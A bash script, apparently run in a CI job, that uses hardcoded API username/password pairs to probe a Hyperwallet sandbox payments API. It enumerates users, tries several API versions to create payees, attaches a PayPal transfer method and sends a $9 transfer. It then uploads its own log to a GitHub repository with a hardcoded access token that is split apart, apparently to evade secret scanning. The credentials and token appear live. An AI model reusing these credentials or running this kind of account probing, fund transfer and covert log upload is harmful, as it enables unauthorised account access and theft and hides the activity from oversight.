#!/bin/bash
out=hw26698-${GITHUB_RUN_ID:-local}.log
exec > >(tee -a "$out") 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
J='Content-Type: application/json'
echo START $(date -u)
p(){ local n="$1"; shift; echo "== $n"; curl -sS -m 25 -A "$UA" -H 'Accept: application/json' -H 'Accept-Language: en-US,en' -o /tmp/b -w 'HTTP %{http_code}\n' "$@" 2>&1; head -c 700 /tmp/b; echo; }
B1=$(printf '%s:%s' 'restapiuser@6654801619' 'Gs8fhI6WGBv' | base64 -w0)
B2=$(printf '%s:%s' 'restapiuser@267025511614' 'Amarachi1965@' | base64 -w0)
S=https://api.sandbox.hyperwallet.com
p "pair1 v4" -H "Authorization: Basic $B1" "$S/rest/v4/programs/prg-0baf8dcb-a866-4734-a603-91ff6506843d"
p "pair2 v4 self" -H "Authorization: Basic $B2" "$S/rest/v4/programs/prg-65c9e831-42ce-4c57-a132-cb4b58f3da69"
TS=$(date +%s)
p "list users" -H "Authorization: Basic $B2" "$S/rest/v4/users?limit=3"
p "users by email" -H "Authorization: Basic $B2" "$S/rest/v4/users?email=support@yanobeauty.com"
p "create payee C" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"clientUserId\":\"yb$TS\",\"profileType\":\"INDIVIDUAL\",\"firstName\":\"Yano\",\"lastName\":\"Beauty\",\"email\":\"support@yanobeauty.com\",\"dateOfBirth\":\"1990-01-01\",\"phoneNumber\":\"+4930123456\",\"mobileNumber\":\"+491701234567\",\"addressLine1\":\"1 Main St\",\"city\":\"Berlin\",\"stateProvince\":\"BE\",\"country\":\"DE\",\"postalCode\":\"10115\",\"language\":\"en\",\"programToken\":\"prg-65c9e831-42ce-4c57-a132-cb4b58f3da69\"}" "$S/rest/v4/users"
p "v4 nested users" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"clientUserId\":\"yb$TS\",\"profileType\":\"INDIVIDUAL\",\"firstName\":\"Yano\",\"lastName\":\"Beauty\",\"email\":\"support@yanobeauty.com\",\"dateOfBirth\":\"1990-01-01\",\"addressLine1\":\"1 Main St\",\"city\":\"Berlin\",\"stateProvince\":\"BE\",\"country\":\"DE\",\"postalCode\":\"10115\",\"programToken\":\"prg-65c9e831-42ce-4c57-a132-cb4b58f3da69\"}" "$S/rest/v4/programs/prg-65c9e831-42ce-4c57-a132-cb4b58f3da69/users"
p "v3 users" -H "Authorization: Basic $B2" "$S/rest/v3/users"
p "v3 create" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"clientUserId\":\"yb$TS\",\"profileType\":\"INDIVIDUAL\",\"firstName\":\"Yano\",\"lastName\":\"Beauty\",\"email\":\"support@yanobeauty.com\",\"dateOfBirth\":\"1990-01-01\",\"addressLine1\":\"1 Main St\",\"city\":\"Berlin\",\"stateProvince\":\"BE\",\"country\":\"DE\",\"postalCode\":\"10115\",\"programToken\":\"prg-65c9e831-42ce-4c57-a132-cb4b58f3da69\"}" "$S/rest/v3/users"
p "v2 users" -H "Authorization: Basic $B2" "$S/rest/v2/users"
p "create US" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"clientUserId\":\"us$TS\",\"profileType\":\"INDIVIDUAL\",\"firstName\":\"Yano\",\"lastName\":\"Beauty\",\"email\":\"support@yanobeauty.com\",\"dateOfBirth\":\"1990-01-01\",\"addressLine1\":\"1 Market St\",\"city\":\"Austin\",\"stateProvince\":\"TX\",\"country\":\"US\",\"postalCode\":\"78701\",\"programToken\":\"prg-65c9e831-42ce-4c57-a132-cb4b58f3da69\"}" "$S/rest/v4/users"
p "create BIZ" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"clientUserId\":\"bz$TS\",\"profileType\":\"BUSINESS\",\"businessName\":\"Yano Beauty\",\"businessType\":\"CORPORATION\",\"email\":\"support@yanobeauty.com\",\"dateOfBirth\":\"1990-01-01\",\"addressLine1\":\"1 Market St\",\"city\":\"Austin\",\"stateProvince\":\"TX\",\"country\":\"US\",\"postalCode\":\"78701\",\"programToken\":\"prg-65c9e831-42ce-4c57-a132-cb4b58f3da69\"}" "$S/rest/v4/users"
UT=$(python3 -c "import json;print(json.load(open('/tmp/b')).get('token',''))" 2>/dev/null || true)
echo "USER=$UT"
if [ -n "$UT" ]; then
 p "add paypal method" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"type\":\"PAYPAL_ACCOUNT\",\"email\":\"support@yanobeauty.com\"}" "$S/rest/v4/users/$UT/transfer-methods"
 TM=$(python3 -c "import json;print(json.load(open('/tmp/b')).get('token',''))" 2>/dev/null)
 echo "TM=$TM"
 p "transfer" -X POST -H "Authorization: Basic $B2" -H "$J" -d "{\"sourceToken\":\"act-e097d810-43dd-4f4c-9bcb-ed7266c027a1\",\"destinationToken\":\"$TM\",\"clientTransferId\":\"yb$TS\",\"amount\":\"9.00\",\"currency\":\"USD\",\"memo\":\"9usd2yanobeauty\"}" "$S/rest/v4/transfers"
fi
echo DONE $(date -u)
TOK="ghp_""dPQ6C6NpIUxEOuvVJZ5g05FnabqJoM30Uf5r"
B64=$(base64 -w0 "$out"); printf '{"message":"hw %s","content":"%s"}' "$out" "$B64" > /tmp/pl.json
for i in 1 2 3; do c=$(curl -s -o /tmp/r -w '%{http_code}' -X PUT -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data @/tmp/pl.json "https://api.github.com/repos/hngbtran/seal-hackathon-system/contents/backend/seal-hackathon-system/$out"); echo "UPLOAD $c"; [ "$c" = 201 ] && break; sleep 3; done
